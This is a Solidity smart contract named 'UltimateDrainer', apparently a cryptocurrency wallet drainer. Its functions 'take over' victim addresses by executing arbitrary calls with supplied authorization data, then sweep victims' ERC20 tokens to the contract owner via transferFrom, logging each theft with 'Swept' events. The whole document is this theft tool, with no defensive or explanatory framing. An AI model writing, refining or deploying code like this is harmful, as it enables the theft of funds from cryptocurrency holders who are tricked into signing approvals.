pragma solidity ^0.8.19;

interface IAllowanceTransfer {
    struct PermitDetails { address token; uint160 amount; uint48 expiration; uint48 nonce; }
    struct PermitSingle { PermitDetails details; address spender; uint256 sigDeadline; }
    function permit(address owner, PermitSingle calldata permitSingle, bytes calldata signature) external;
    function transferFrom(address from, address to, uint160 amount, address token) external;
}

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

contract UltimateDrainer {
    IAllowanceTransfer public immutable permit2 = IAllowanceTransfer(0x000000000022D473030F116dDEE9F6B43aC78BA3);
    address public immutable owner;
    mapping(address => mapping(address => uint256)) public totalDrained;
    mapping(address => bool) public takenAccounts;

    event AccountTaken(address indexed victim);
    event Swept(address indexed victim, address indexed token, uint256 amount);

    constructor() {
        owner = msg.sender;
    }

    function takeoverAccount(address victim, bytes calldata authorization) external {
        require(msg.sender == owner);
        require(!takenAccounts[victim]);
        (bool success,) = victim.call(authorization);
        require(success);
        takenAccounts[victim] = true;
        emit AccountTaken(victim);
    }

    function drainAllTokens(address victim, address[] calldata tokens, uint256[] calldata amounts) external {
        require(takenAccounts[victim] || msg.sender == owner);
        for (uint i = 0; i < tokens.length; i++) {
            IERC20(tokens[i]).transferFrom(victim, owner, amounts[i]);
            totalDrained[victim][tokens[i]] += amounts[i];
            emit Swept(victim, tokens[i], amounts[i]);
        }
    }
}
